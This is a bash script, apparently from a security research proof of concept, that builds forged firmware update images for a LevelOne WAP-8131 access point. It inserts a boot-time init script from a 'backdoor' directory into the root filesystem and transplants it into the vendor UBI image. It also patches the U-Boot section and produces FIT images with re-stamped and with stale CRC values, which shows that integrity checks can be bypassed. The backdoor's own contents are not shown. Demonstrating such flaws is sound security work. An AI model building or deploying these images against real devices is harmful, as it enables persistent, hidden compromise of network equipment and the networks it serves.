#!/usr/bin/env bash
# B02-03 (LevelOne WAP-8131) -- build the PoC firmware images (attacker-controlled update file).
#
# What is changed versus the vendor image (everything else is byte-identical):
#   * "ubi" section (rootfs):  the ubi_rootfs SquashFS is rebuilt with one extra OpenWrt init
#                              script (poc/backdoor/etc/init.d/fwsign_poc + rc.d symlink) and
#                              transplanted into the vendor UBI image; no header is touched.
#   * "u-boot" section:        one byte of the banner string ("U-Boot 2016.01 (Jul 23 2021 - 10:30:15")
#                              changed (minute digit '0' -> '1').
#   * evil_restamp.ubin        = both changes, FIT crc32 values re-stamped (a "clean" forgery)
#   * evil_badcrc.ubin         = both changes, FIT crc32 values left stale (shows CRC is not checked)
# usage: forge_evil_image.sh <workdir>     (needs unpack.sh output in <workdir>/x)
set -eu
W=$1
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
HERE=$(cd "$(dirname "$0")" && pwd)
IMG=$(printf '%s' "$W"/x/zip/*.ubin)
V=$(printf '%s' "$W"/x/vols/firmware.ubi)
UBI=ubi-9fd737028cd79a41a74d3e4ebb2bf64641192641
UB=u-boot-5ed2e0a3d5935e809588d1f80dcea2110fe518de
OUT=$W/poc; mkdir -p "$OUT"
{
echo "# forged images built $(date -Is) from $(basename "$IMG")"
# 1) rootfs with the extra init script -> SquashFS (xz, 256 KiB blocks, as the vendor image).
#    Fixed timestamps make the build reproducible (otherwise every run yields different digests).
rm -rf "$W/x/rootfs_poc"; cp -a "$W/x/rootfs" "$W/x/rootfs_poc"
cp "$HERE/backdoor/etc/init.d/fwsign_poc" "$W/x/rootfs_poc/etc/init.d/"
chmod 755 "$W/x/rootfs_poc/etc/init.d/fwsign_poc"
ln -s ../init.d/fwsign_poc "$W/x/rootfs_poc/etc/rc.d/S99fwsign_poc"
mksquashfs "$W/x/rootfs_poc" "$OUT/ubi_rootfs_poc.squashfs" -comp xz -b 262144 -no-xattrs -all-root -noappend \
	-no-exports -no-progress -processors 8 -p "dev/console c 600 0 0 5 1" -mkfs-time 1668562786 -all-time 1668562786 > /dev/null
echo "ubi_rootfs_poc.squashfs: $(stat -c %s "$OUT/ubi_rootfs_poc.squashfs") bytes (vendor SquashFS: $(stat -c %s "$V"/*_vol-ubi_rootfs.ubifs) incl. padding, volume capacity 21585920)"
# 2) transplant into the vendor UBI image (only LEB data of volume ubi_rootfs changes)
python3 -I "$HERE/ubi.py" transplant "$W/x/ubi/firmware.ubi" "$OUT/firmware_poc.ubi" ubi_rootfs "$OUT/ubi_rootfs_poc.squashfs"
# 3) FIT forgery
python3 -I "$HERE/fit.py" forge "$IMG" "$OUT/evil_restamp.ubin" --replace "$UBI:$OUT/firmware_poc.ubi" --patch "$UB:517803:31"
python3 -I "$HERE/fit.py" forge "$IMG" "$OUT/evil_badcrc.ubin"  --no-restamp --replace "$UBI:$OUT/firmware_poc.ubi" --patch "$UB:517803:31"
sha256sum "$IMG" "$OUT/evil_restamp.ubin" "$OUT/evil_badcrc.ubin" "$OUT/firmware_poc.ubi"
python3 -I - "$OUT/evil_restamp.ubin" <<'EOF'
import hashlib, sys
b = open(sys.argv[1], 'rb').read()
o, s = 3184372, 29622272
print('forged "ubi" section md5', hashlib.md5(b[o:o + s]).hexdigest())
o, s = 2579040, 605104
print('forged "u-boot" section, dd conv=sync padded to 2048, md5', hashlib.md5(b[o:o + s] + b'\0' * ((-s) % 2048)).hexdigest())
EOF
} 2>&1 | tee "$OUT/forge.log"
